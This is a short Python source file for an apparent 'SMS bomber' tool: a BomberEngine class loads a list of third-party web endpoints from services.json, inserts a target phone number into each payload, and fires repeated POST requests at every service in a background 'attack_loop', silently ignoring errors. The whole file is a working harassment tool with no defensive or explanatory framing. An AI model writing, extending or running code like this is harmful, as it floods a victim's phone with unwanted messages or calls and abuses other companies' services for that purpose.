import json
import urllib.request
import threading

class BomberEngine:
    def __init__(self):
        self.services = []
        self.load_services()

    def load_services(self):
        try:
            with open("services.json", "r", encoding="utf-8") as f:
                self.services = json.load(f)
        except:
            self.services = []

    def send_request(self, service, phone):
        try:
            payload = service["payload"].replace("{phone}", phone).encode('utf-8')
            req = urllib.request.Request(
                service["url"],
                data=payload,
                headers=service.get("headers", {}),
                method=service.get("method", "POST")
            )
            with urllib.request.urlopen(req, timeout=5) as resp:
                pass
        except:
            pass

    def attack_loop(self, phone, rounds=10):
        for _ in range(rounds):
            for svc in self.services:
                self.send_request(svc, phone)

    def run(self, phone):
        threading.Thread(target=self.attack_loop, args=(phone,), daemon=True).start()
